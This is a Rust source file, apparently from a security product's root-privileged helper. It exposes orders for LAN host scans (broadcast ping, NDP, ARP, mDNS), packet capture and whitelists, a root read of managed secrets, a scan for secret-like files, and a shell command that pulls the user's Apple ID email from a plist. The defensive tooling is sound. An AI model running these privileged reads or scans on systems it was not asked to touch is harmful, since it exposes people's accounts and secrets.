#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use crate::helper_rx::logged_order_error;
use crate::helper_rx::{order_error, CARGO_PKG_VERSION};
use crate::logger::get_all_logs;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use crate::peer_ids::get_peer_ids;
use crate::runner_cli::run_cli;
use anyhow::Result;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
use base64::{engine::general_purpose, Engine as _};
use flodbadd::broadcast::scan_hosts_broadcast;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use flodbadd::capture::FlodbaddCapture;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use flodbadd::capture_start::CaptureStartError;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
use flodbadd::fim::{FimMode, FimWatcher};
use flodbadd::interface::*;
use flodbadd::ip::*;
use flodbadd::mdns::mdns_flush;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use flodbadd::name_lookup::NameLookup;
use flodbadd::neighbors::scan_neighbors;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
use flodbadd::sessions::SessionFilter;
use lazy_static::lazy_static;
use serde_json;
use std::net::{IpAddr, Ipv4Addr};
use std::sync::Arc;
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    any(feature = "packetcapture", feature = "fim")
))]
use std::time::Instant;
use tokio::time::{sleep, Duration};
use tracing::{error, info, warn};
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
use undeadlock::CustomMutex;
use undeadlock::CustomRwLock;

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
lazy_static! {
    pub static ref CAPTURE: Arc<CustomRwLock<FlodbaddCapture>> =
        Arc::new(CustomRwLock::new(FlodbaddCapture::new()));
}

lazy_static! {
    // Current default interface
    pub static ref INTERFACES: Arc<CustomRwLock<FlodbaddInterfaces>> =
        Arc::new(CustomRwLock::new(FlodbaddInterfaces::new()));
    pub static ref INTERFACES_SIGNATURE: Arc<CustomRwLock<String>> = Arc::new(CustomRwLock::new(String::new()));
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
lazy_static! {
    pub static ref FIM_WATCHER: Arc<CustomRwLock<Option<FimWatcher>>> =
        Arc::new(CustomRwLock::new(None));
    /// Held by start_file_monitor and stop_file_monitor from the take to
    /// the store, so a stop and a start never overlap (as when the stop ran
    /// under FIM_WATCHER's write guard). The readers never take it.
    static ref FIM_LIFECYCLE: CustomMutex<()> = CustomMutex::new(());
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
const FIM_PROCESS_ATTRIBUTION_BACKFILL_LIMIT: usize = 128;

/// Run an order's blocking work (file system reads and walks, process table
/// reads, handle probes, process spawns, large serializations) on the
/// runtime's blocking pool and wait for it. Every order the app sends shares
/// the helper's async workers, and blocking work on one of them holds it for
/// as long as the work takes. The closure owns what it needs: no lock guard
/// crosses into it. `order` names the order in the error of a task that
/// panicked ([`join_error`]).
///
/// The closure runs on a blocking-pool thread, not the order's: thread-local
/// tables (flodbadd's per-thread test tables, the Windows long-path cache)
/// are that thread's.
async fn run_blocking<T, F>(order: &'static str, work: F) -> Result<T>
where
    F: FnOnce() -> T + Send + 'static,
    T: Send + 'static,
{
    tokio::task::spawn_blocking(move || {
        #[cfg(test)]
        blocking_probe::enter(order);
        work()
    })
    .await
    .map_err(|e| join_error(order, e))
}

/// [`run_blocking`] for an order that reads or walks the user's files below
/// `place` (empty for more than one), which may lie on a disk that does not
/// answer: past [`HELPER_COLLECTION_LIMIT`](crate::agent_transcripts::time_limit::HELPER_COLLECTION_LIMIT)
/// the order is answered with an error, before its caller stops waiting. The
/// caller then knows nothing of these files; it is not told there are none.
async fn run_reading<T, F>(order: &'static str, place: &str, work: F) -> Result<T>
where
    F: FnOnce() -> Result<T> + Send + 'static,
    T: Send + 'static,
{
    use crate::agent_transcripts::time_limit::{within, HELPER_COLLECTION_LIMIT};
    within(order, place, HELPER_COLLECTION_LIMIT, move || {
        #[cfg(test)]
        blocking_probe::enter(order);
        work()
    })
    .await
}

/// The error of a blocking task (or of an order's own task) that did not
/// return: `"<label> task panicked"` for a panic, without the panic's
/// message (it can quote a path under the user's home; the panic hook
/// reports the panic itself), `"<label> task failed: ..."` otherwise.
fn join_error(label: &str, error: tokio::task::JoinError) -> anyhow::Error {
    if error.is_panic() {
        anyhow::anyhow!("{} task panicked", label)
    } else {
        anyhow::anyhow!("{} task failed: {}", label, error)
    }
}

/// Test hook in [`run_blocking`] and at a few named points: an armed point
/// counts its entries and sleeps on entry (stands in for an order's blocking
/// work), waits until a timer task ticked (so a test can tell whether that
/// work holds the async worker the timer runs on), or panics (a failure at
/// that point).
#[cfg(test)]
pub(crate) mod blocking_probe {
    use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, Ordering};
    use std::sync::{Arc, LazyLock};
    use std::time::{Duration, Instant};
    use undeadlock::CustomDashMap;

    /// (sleep on entry, entries, panic on entry)
    type Probe = (Duration, Arc<AtomicU32>, bool);

    /// The ticks of a timer task, and whether it ticked while the blocking
    /// work ran.
    #[derive(Clone, Default)]
    pub(crate) struct Timer {
        pub(crate) ticks: Arc<AtomicU64>,
        pub(crate) ran: Arc<AtomicBool>,
    }

    static TIMERS: LazyLock<CustomDashMap<&'static str, (Timer, Duration)>> =
        LazyLock::new(|| CustomDashMap::new("helper_blocking_probe_timers"));

    /// The work of `order` ends once `timer` ticked three times, or after
    /// `limit`: on another thread than the timer's worker it sees the ticks,
    /// however slow the machine is; on that worker there are none to see.
    pub(crate) fn arm_until_timer(order: &'static str, timer: Timer, limit: Duration) {
        TIMERS.insert(order, (timer, limit));
        arm(order, Duration::ZERO);
    }

    static PROBES: LazyLock<CustomDashMap<&'static str, Probe>> =
        LazyLock::new(|| CustomDashMap::new("helper_blocking_probes"));

    pub(crate) fn arm(order: &'static str, delay: Duration) {
        PROBES.insert(order, (delay, Arc::new(AtomicU32::new(0)), false));
    }

    /// Used by the file monitor's start test and by the print-mode read
    /// test, which is compiled without the `fim` feature too.
    pub(crate) fn arm_panic(order: &'static str) {
        PROBES.insert(order, (Duration::ZERO, Arc::new(AtomicU32::new(0)), true));
    }

    pub(crate) fn disarm(order: &'static str) {
        PROBES.remove(order);
        TIMERS.remove(order);
    }

    pub(crate) fn entered(order: &'static str) -> u32 {
        PROBES
            .get(order)
            .map(|probe| probe.value().1.load(Ordering::SeqCst))
            .unwrap_or(0)
    }

    pub(crate) fn enter(order: &'static str) {
        let armed = PROBES
            .get(order)
            .map(|probe| (probe.value().0, probe.value().1.clone(), probe.value().2));
        if let Some((delay, entries, panics)) = armed {
            entries.fetch_add(1, Ordering::SeqCst);
            if panics {
                panic!("blocking probe {} armed to panic", order);
            }
            std::thread::sleep(delay);
            let timer = TIMERS.get(order).map(|entry| entry.value().clone());
            if let Some((timer, limit)) = timer {
                let (from, entered) = (timer.ticks.load(Ordering::SeqCst), Instant::now());
                while timer.ticks.load(Ordering::SeqCst) < from + 3 {
                    if entered.elapsed() > limit {
                        return;
                    }
                    std::thread::sleep(Duration::from_millis(5));
                }
                timer.ran.store(true, Ordering::SeqCst);
            }
        }
    }
}

/// bincode, then base64: the envelope the file-event order carries over the
/// string-only channel. Returns the encoded text and the bincode length.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
fn encode_bincode_base64<T: serde::Serialize>(
    value: &T,
) -> std::result::Result<(String, usize), bincode::error::EncodeError> {
    let bytes = bincode::serde::encode_to_vec(value, bincode::config::standard())?;
    let bincode_len = bytes.len();
    Ok((general_purpose::STANDARD.encode(&bytes), bincode_len))
}

// Detect and check interface changes
pub async fn check_interfaces_changes() -> bool {
    let interfaces = get_valid_network_interfaces();

    let mut interfaces_changed = false;
    *INTERFACES.write().await = interfaces.clone();
    let interfaces_signature = interfaces.signature();
    if *INTERFACES_SIGNATURE.read().await != interfaces_signature {
        *INTERFACES_SIGNATURE.write().await = interfaces_signature;
        interfaces_changed = true;
    }
    return interfaces_changed;
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_peer_ids(username: &str) -> Result<String> {
    let peer_ids = get_peer_ids(username).await;
    Ok(serde_json::to_string(&peer_ids)?)
}

pub async fn utility_broadcast_ping(broadcast_addr: &str) -> Result<String> {
    let broadcast_addr = match broadcast_addr.parse::<Ipv4Addr>() {
        Ok(addr) => addr,
        Err(e) => {
            error!("Error parsing broadcast address {}: {}", broadcast_addr, e);
            return order_error(
                &format!("error parsing broadcast address {}: {}", broadcast_addr, e),
                false,
            );
        }
    };

    match scan_hosts_broadcast(
        broadcast_addr,
        1000, // 1 second timeout
        3,    // 3 attempts
    )
    .await
    {
        Ok(ips) => {
            info!("Broadcast scan results: {:?}", ips);
            Ok(serde_json::to_string(&ips)?)
        }
        Err(e) => {
            warn!("Error performing broadcast_ping: {}", e);
            order_error(&format!("error performing broadcast_ping: {}", e), false)
        }
    }
}

pub async fn utility_get_neighbors(interface_name: &str) -> Result<String> {
    let interface = interface_name.to_string();
    match scan_neighbors(Some(&interface)).await {
        Ok(ips) => {
            info!("NDP scan results: {:?}", ips);
            Ok(serde_json::to_string(&ips)?)
        }
        Err(e) => {
            warn!("Error scanning NDP: {}", e);
            order_error(&format!("error scanning NDP: {}", e), false)
        }
    }
}

pub async fn utility_arp_resolve(addresses: &str) -> Result<String> {
    let pairs: Vec<(String, String)> = serde_json::from_str(addresses)?;
    let results = flodbadd::arp::arp_resolve_batch(&pairs).await;
    info!("ARP results: {:?}", results);
    let serializable: Vec<(String, String, String)> = results
        .into_iter()
        .map(|(iface, ip, mac)| (iface, ip, mac.to_string()))
        .collect();
    Ok(serde_json::to_string(&serializable)?)
}

pub async fn utility_mdns_resolve(addresses: &str) -> Result<String> {
    let ips: Vec<IpAddr> = serde_json::from_str(addresses)?;
    let results = flodbadd::mdns::mdns_resolve_batch(&ips).await;
    let serializable: Vec<(IpAddr, String, String, Vec<String>)> = results
        .into_iter()
        .map(|(ip, hostname, mac, services)| (ip, hostname, mac.to_string(), services))
        .collect();
    Ok(serde_json::to_string(&serializable)?)
}

pub async fn utility_getappleid_email(username: &str) -> Result<String> {
    // Use full path to plist file since defaults doesn't respect HOME when running as root.
    // The account's home reaches a personated command as EDAMAME_USER_HOME.
    run_cli(
        r#"defaults read "${EDAMAME_USER_HOME:-$HOME}/Library/Preferences/MobileMeAccounts.plist" Accounts | grep AccountID | grep -o "\".*\"" | sed "s/\"//g" | tr -d "\n""#,
        username,
        true,
        None,
    ).await
}

pub async fn utility_helper_check() -> Result<String> {
    // Return current helper version
    Ok(CARGO_PKG_VERSION.to_string())
}

pub async fn utility_helper_flags() -> Result<String> {
    Ok(crate::helper_state::get_helper_flags())
}

/// Which helper process is answering. `instance_id` is new in every process,
/// so the core can tell a restarted helper from the one it configured even
/// when the restart fell between two of its availability checks: the 2.0.7
/// PKG upgrade on lab-mac started the helper three times in 21 s, the app
/// never saw it unavailable, and the file monitor it had started was gone.
/// State the core pushes (capture, its policy, the file monitor) lives in
/// this process only; the core re-applies it when the id changes. Helpers
/// before 2.0.8 do not know this order.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct HelperInstanceInfo {
    pub instance_id: String,
    /// RFC 3339, taken when the helper started its interface monitor.
    pub started_at: String,
    pub pid: u32,
    pub version: String,
}

static HELPER_INSTANCE: once_cell::sync::Lazy<HelperInstanceInfo> =
    once_cell::sync::Lazy::new(|| HelperInstanceInfo {
        instance_id: uuid::Uuid::new_v4().to_string(),
        started_at: chrono::Utc::now().to_rfc3339(),
        pid: std::process::id(),
        version: CARGO_PKG_VERSION.to_string(),
    });

pub fn helper_instance() -> &'static HelperInstanceInfo {
    &HELPER_INSTANCE
}

pub async fn utility_helper_instance() -> Result<String> {
    Ok(serde_json::to_string(helper_instance())?)
}

/// The helper's model authenticity snapshot: its threat model is the copy
/// it runs elevated scripts from, and its lists are the ones capture
/// matches. Thin delegate to the shared snapshot, which a standalone core
/// reads directly. Helpers before 2.0.3 do not know this order.
pub async fn utility_model_authenticity() -> Result<String> {
    let snapshot = crate::model_authenticity::snapshot().await;
    serde_json::to_string(&snapshot)
        .map_err(|e| anyhow::anyhow!("Failed to serialize the model authenticity snapshot: {}", e))
}

pub async fn utility_get_logs() -> Result<String> {
    // Formats the whole log ring (up to 20,000 lines) into one text.
    run_blocking("get_logs", get_all_logs).await
}

/// The user's crash-report setting, sent by the app's core: the helper runs
/// as root / SYSTEM and cannot read the user's settings, so it sends nothing
/// to Sentry until a core tells it the user allows it. `arg1` is "true" or
/// "false"; anything else is refused and changes nothing. Thin delegate to
/// the logger's switch, which a standalone core sets directly. Helpers
/// before 2.0.3 do not know this order.
pub async fn utility_set_error_reporting(enabled: &str) -> Result<String> {
    let enabled = match enabled.trim() {
        "true" => true,
        "false" => false,
        other => {
            return Err(anyhow::anyhow!(
                "set_error_reporting expects true or false, got '{}'",
                other
            ))
        }
    };
    crate::logger::set_error_reporting_enabled(enabled);
    Ok(enabled.to_string())
}

/// The organization's managed secrets file (Hub PIN, LLM / Portal key). The
/// helper runs as root / SYSTEM and the file is root-only; the sandboxed app
/// cannot read it itself. Thin delegate to the shared reader, which a
/// standalone core calls directly.
pub async fn utility_get_managed_secrets() -> Result<String> {
    // A file read (an antivirus may scan it on open).
    let read = run_blocking(
        "get_managed_secrets",
        crate::managed_config::read_managed_secrets,
    )
    .await?;
    serde_json::to_string(&read)
        .map_err(|e| anyhow::anyhow!("Failed to serialize managed secrets: {}", e))
}

/// The answer to a capture order whose `step` ("start", "restart") failed.
/// The capture logs why it does not start itself, once per change of cause,
/// a condition of the host as a warning (`CaptureStartError`): the
/// application asks again every few minutes, and an error here would report
/// a host without Npcap at each of them. Any other error is reported.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
fn capture_order_error(step: &str, e: &anyhow::Error) -> Result<String> {
    let comment = format!("capture {} failed: {}", step, e);
    if e.is::<CaptureStartError>() {
        logged_order_error(&comment)
    } else {
        order_error(&comment, false)
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_start_capture() -> Result<String> {
    if CAPTURE.read().await.is_capturing().await {
        info!("Capture already running, skipping start");
        return Ok("".to_string());
    }
    let interfaces = INTERFACES.read().await.clone();
    crate::vuln_detector_params::sync_capture_params();
    let capture_start_result = CAPTURE.write().await.start(&interfaces).await;
    if let Err(e) = capture_start_result {
        return capture_order_error("start", &e);
    }
    Ok("".to_string())
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_stop_capture() -> Result<String> {
    if !CAPTURE.read().await.is_capturing().await {
        info!("Capture not running, skipping stop");
        return Ok("".to_string());
    }
    CAPTURE.write().await.stop().await;
    Ok("".to_string())
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_restart_capture() -> Result<String> {
    let interfaces = INTERFACES.read().await.clone();
    crate::vuln_detector_params::sync_capture_params();
    if !CAPTURE.read().await.is_capturing().await {
        info!("Capture not running, starting instead of restarting");
        let result = CAPTURE.write().await.start(&interfaces).await;
        if let Err(e) = result {
            return capture_order_error("start", &e);
        }
    } else {
        let result = CAPTURE.write().await.restart(&interfaces).await;
        if let Err(e) = result {
            return capture_order_error("restart", &e);
        }
    }
    Ok("".to_string())
}

/// Drop the captured sessions without stopping the capture (the core's
/// `clear_detections`).
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_clear_capture_sessions() -> Result<String> {
    CAPTURE.read().await.clear_sessions().await;
    info!("Captured sessions cleared");
    Ok("".to_string())
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_is_capturing() -> Result<String> {
    let is_capturing = CAPTURE.read().await.is_capturing().await;
    let result = is_capturing.to_string();
    tracing::debug!("Returning is_capturing: {}", result);
    Ok(result)
}

/// What the capture runs on and what of it ended, with the cause and the time
/// (`flodbadd::capture_end::CaptureRun`), as JSON. Answered from memory, as
/// `is_capturing`.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_capture_run() -> Result<String> {
    let run = CAPTURE.read().await.capture_run().await;
    Ok(serde_json::to_string(&run)?)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_set_whitelist(whitelist_name: &str) -> Result<String> {
    match CAPTURE.write().await.set_whitelist(whitelist_name).await {
        Ok(_) => Ok("".to_string()),
        Err(e) => {
            error!("Error setting whitelist: {}", e);
            order_error(&format!("error setting whitelist: {}", e), false)
        }
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_set_custom_whitelists(whitelist_json: &str) -> Result<String> {
    CAPTURE
        .write()
        .await
        .set_custom_whitelists(whitelist_json)
        .await;
    Ok("".to_string())
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_create_custom_whitelists() -> Result<String> {
    // The learner folds rotating host names into families under the
    // ownership facts of the helper's own params copy.
    let ownership = crate::vuln_detector_params::whitelist_host_ownership();
    let whitelist = match CAPTURE
        .write()
        .await
        .create_custom_whitelists_with_options(false, ownership.as_ref())
        .await
    {
        Ok(whitelist) => whitelist,
        Err(e) => {
            error!("Error creating custom whitelists: {}", e);
            return order_error(&format!("error creating custom whitelists: {}", e), false);
        }
    };
    tracing::debug!("Returning whitelist: {}", whitelist);
    Ok(whitelist)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_augment_custom_whitelists() -> Result<(String, f64)> {
    let ownership = crate::vuln_detector_params::whitelist_host_ownership();
    let result = CAPTURE
        .write()
        .await
        .augment_custom_whitelists_with_ownership(ownership.as_ref())
        .await
        .map_err(|e| {
            error!("Error augmenting custom whitelists: {}", e);
            anyhow::anyhow!("error augmenting custom whitelists: {}", e)
        })?;
    tracing::debug!(
        "Returning whitelist: {}, % similarity: {}",
        result.0,
        result.1
    );
    Ok(result)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_merge_custom_whitelists(
    whitelist1_json: &str,
    whitelist2_json: &str,
) -> Result<String> {
    let whitelist =
        match FlodbaddCapture::merge_custom_whitelists(whitelist1_json, whitelist2_json).await {
            Ok(whitelist) => whitelist,
            Err(e) => {
                error!("Error merging custom whitelists: {}", e);
                return order_error(&format!("error merging custom whitelists: {}", e), false);
            }
        };
    tracing::debug!("Returning whitelist: {}", whitelist);
    Ok(whitelist)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_compare_custom_whitelists(
    whitelist1_json: &str,
    whitelist2_json: &str,
) -> Result<f64> {
    let diff_percentage =
        match FlodbaddCapture::compare_custom_whitelists(whitelist1_json, whitelist2_json).await {
            Ok(diff) => diff,
            Err(e) => {
                error!("Error comparing custom whitelists: {}", e);
                return Err(anyhow::anyhow!("error comparing custom whitelists: {}", e));
            }
        };
    tracing::debug!("Returning whitelist difference: {}%", diff_percentage);
    Ok(diff_percentage)
}

/// The custom blacklists of the helper's capture; an empty text drops them.
/// An error when they do not load. Helpers before 2.4.3 answered that they
/// had taken them either way.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_set_custom_blacklists(blacklist_json: &str) -> Result<String> {
    let loaded = CAPTURE
        .write()
        .await
        .set_custom_blacklists(blacklist_json)
        .await;
    match loaded {
        Ok(()) => Ok("".to_string()),
        // flodbadd logged why; it now matches the published lists.
        Err(e) => logged_order_error(&format!("set_custom_blacklists: {}", e)),
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_set_filter(filter: &str) -> Result<String> {
    match serde_json::from_str::<SessionFilter>(filter) {
        Ok(filter) => CAPTURE.write().await.set_filter(filter).await,
        Err(e) => {
            error!("Invalid argument for set_filter {} : {}", filter, e);
            return order_error(
                &format!("invalid argument for set_filter: {}", filter),
                false,
            );
        }
    };
    Ok("".to_string())
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_filter() -> Result<String> {
    let filter = CAPTURE.read().await.get_filter().await;
    let json_filter = match serde_json::to_string(&filter) {
        Ok(json) => json,
        Err(e) => {
            error!("Error serializing filter to JSON: {}", e);
            return order_error(&format!("error serializing filter to JSON: {}", e), false);
        }
    };
    info!("Returning filter: {}", json_filter);
    Ok(json_filter)
}

/// Who the helper's capture asks for the names of network addresses
/// (`flodbadd::name_lookup::NameLookup`: `public`, `system` or `none`), sent
/// by the app's core before it starts the capture here and whenever the
/// setting changes. In force at once, also while the capture runs, and kept
/// until the helper restarts: the core keeps the setting. Anything else is
/// refused and changes nothing. Helpers before 2.4.3 do not know this order:
/// they ask the three public services.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_set_name_lookup(lookup: &str) -> Result<String> {
    let lookup = lookup
        .parse::<NameLookup>()
        .map_err(|e| anyhow::anyhow!("set_name_lookup: {}", e))?;
    CAPTURE.read().await.set_name_lookup(lookup);
    Ok("".to_string())
}

/// The setting the helper's capture holds and, for `system`, the computer's
/// resolvers as they read now or why they cannot be read: a
/// `flodbadd::name_lookup::NameLookupStatus` as JSON. Read outside the
/// capture's lock: the system may take seconds to answer.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_name_lookup() -> Result<String> {
    let lookup = CAPTURE.read().await.name_lookup();
    let status = flodbadd::resolver::name_lookup_status(lookup).await;
    serde_json::to_string(&status)
        .map_err(|e| anyhow::anyhow!("Failed to serialize the name lookup status: {}", e))
}

/// `reader`: the version tag the application asked with, empty from one before
/// the tag ([`crate::session_payload`]).
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_sessions(incremental: bool, reader: &str) -> Result<String> {
    let start = Instant::now();
    info!("Starting get_sessions (incremental: {})", incremental);
    let sessions = CAPTURE.read().await.get_sessions(incremental).await;
    let fetch_elapsed_ms = start.elapsed().as_millis();
    let session_count = sessions.len();
    // Use bincode for efficient binary serialization (5-10x smaller/faster than JSON)
    // Then base64 encode for transport over the string-based protobuf channel.
    // Both passes over every returned session run on the blocking pool.
    let reader = reader.to_string();
    let encoded = run_blocking("get_sessions", move || {
        crate::session_payload::encode_sessions(&sessions, &reader)
    })
    .await?;
    let (encoded, bincode_len) = match encoded {
        Ok(encoded) => encoded,
        Err(e) => {
            error!("Error serializing sessions to bincode: {}", e);
            return order_error(
                &format!("error serializing sessions to bincode: {}", e),
                false,
            );
        }
    };
    info!(
        "Returning {} sessions, incremental: {}, size: {} bytes (bincode: {} bytes, fetch: {}ms, encoded: {}ms)",
        session_count,
        incremental,
        encoded.len(),
        bincode_len,
        fetch_elapsed_ms,
        start.elapsed().as_millis()
    );
    Ok(encoded)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_packet_stats() -> Result<String> {
    let stats = CAPTURE.read().await.get_packet_stats().await;
    let json_stats = match serde_json::to_string(&stats) {
        Ok(json) => json,
        Err(e) => {
            error!("Error serializing packet stats to JSON: {}", e);
            return order_error(
                &format!("error serializing packet stats to JSON: {}", e),
                false,
            );
        }
    };
    info!("Returning packet stats: {}", json_stats);
    Ok(json_stats)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_whitelist_conformance() -> Result<String> {
    let conformance = CAPTURE
        .read()
        .await
        .get_whitelist_conformance()
        .await
        .to_string();
    info!("Returning whitelist conformance: {}", conformance);
    Ok(conformance)
}

/// `reader`: as for [`utility_get_sessions`].
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_whitelist_exceptions(incremental: bool, reader: &str) -> Result<String> {
    let exceptions = CAPTURE
        .read()
        .await
        .get_whitelist_exceptions(incremental)
        .await;
    let exception_count = exceptions.len();
    // Use bincode for efficient binary serialization, on the blocking pool
    let reader = reader.to_string();
    let encoded = match run_blocking("get_whitelist_exceptions", move || {
        crate::session_payload::encode_sessions(&exceptions, &reader)
    })
    .await?
    {
        Ok((encoded, _)) => encoded,
        Err(e) => {
            error!("Error serializing whitelist exceptions to bincode: {}", e);
            return order_error(
                &format!("error serializing whitelist exceptions to bincode: {}", e),
                false,
            );
        }
    };
    info!(
        "Returning {} whitelist exceptions, incremental: {}, size: {} bytes (bincode+base64)",
        exception_count,
        incremental,
        encoded.len()
    );
    Ok(encoded)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_whitelists() -> Result<String> {
    let json = CAPTURE.read().await.get_whitelists().await;
    info!("Returning whitelists JSON");
    Ok(json)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_blacklists() -> Result<String> {
    let json = CAPTURE.read().await.get_blacklists().await;
    info!("Returning blacklists JSON");
    Ok(json)
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "packetcapture"
))]
pub async fn utility_get_whitelist_name() -> Result<String> {
    let name = CAPTURE.read().await.get_whitelist_name().await;
    info!("Returning whitelist name: {}", name);
    Ok(name)
}

#[cfg(any(target_os = "macos", target_os = "linux", target_os = "windows"))]
pub fn start_interface_monitor() {
    // Called once at helper start: fix the instance identity (and its
    // `started_at`) now rather than at the core's first question.
    let _ = helper_instance();
    let rt = crate::runtime::handle();

    #[cfg(all(
        any(target_os = "macos", target_os = "linux", target_os = "windows"),
        feature = "packetcapture"
    ))]
    let capture = CAPTURE.clone();

    rt.spawn(async move {
        // Initialize the cache immediately on startup, not just on changes
        let initial_interfaces = get_valid_network_interfaces();
        *INTERFACES.write().await = initial_interfaces.clone();
        *INTERFACES_SIGNATURE.write().await = initial_interfaces.signature();

        if !initial_interfaces.is_empty() {
            info!(
                "Helper startup: Initializing local IP cache with {} interfaces",
                initial_interfaces.len()
            );
            init_local_cache(&initial_interfaces);
        } else {
            warn!("Helper startup: No interfaces found for cache initialization");
        }

        loop {
            if check_interfaces_changes().await {
                let interfaces = INTERFACES.read().await.clone();
                // Handle capture restart
                #[cfg(all(
                    any(target_os = "macos", target_os = "linux", target_os = "windows"),
                    feature = "packetcapture"
                ))]
                {
                    let is_capturing = capture.read().await.is_capturing().await;
                    if is_capturing {
                        info!("Interfaces changed, restarting capture on {:?}", interfaces);
                        match capture.write().await.restart(&interfaces).await {
                            Ok(outcome) if outcome.restarted() => {
                                info!("Capture restarted successfully");
                            }
                            // Skipped (same interfaces, none, or not
                            // capturing): not a restart.
                            Ok(outcome) => {
                                tracing::debug!("Capture not restarted: {:?}", outcome);
                            }
                            // The capture logged the cause.
                            Err(e) if e.is::<CaptureStartError>() => {
                                warn!("Interfaces changed, capture not restarted: {}", e);
                            }
                            Err(e) => {
                                error!("Failed to restart capture: {}", e);
                            }
                        }
                    }
                }
                // Initialize the local IP cache
                info!("Interfaces changed, initializing local IP cache");
                init_local_cache(&interfaces);
                // mDNS flush
                info!("Interfaces changed, flushing mDNS cache");
                mdns_flush().await;
            }
            sleep(Duration::from_secs(10)).await;
        }
    });
}

/// Budgeted secret-content scan (`secret_content_scan::scan_secret_like_files`).
/// `reply` is `arg2`: [`crate::helper_tx::BUDGETED_REPLY_ARG`] gets the whole
/// `SecretContentScan` (matches plus `truncated`); anything else -- the empty
/// `arg2` every core before 2.0.3 sends -- gets the bare match array those
/// cores parse. Thin delegate; the standalone core calls the same function
/// in-process.
pub async fn utility_scan_secret_content(paths_json: &str, reply: &str) -> Result<String> {
    let paths: Vec<String> = serde_json::from_str(paths_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse secret-content scan paths: {}", e))?;
    // Up to the 25 s scan budget of file reads: on the blocking pool, so a
    // slow scan does not hold an async worker the helper's other orders need.
    let scan = tokio::task::spawn_blocking(move || {
        crate::secret_content_scan::scan_secret_like_files(&paths)
    })
    .await
    .map_err(|e| join_error("Secret-content scan", e))?;
    if reply == crate::helper_tx::BUDGETED_REPLY_ARG {
        serde_json::to_string(&scan)
    } else {
        serde_json::to_string(&scan.matches)
    }
    .map_err(|e| anyhow::anyhow!("Failed to serialize secret-content matches: {}", e))
}

/// How each queried agent harness process was launched
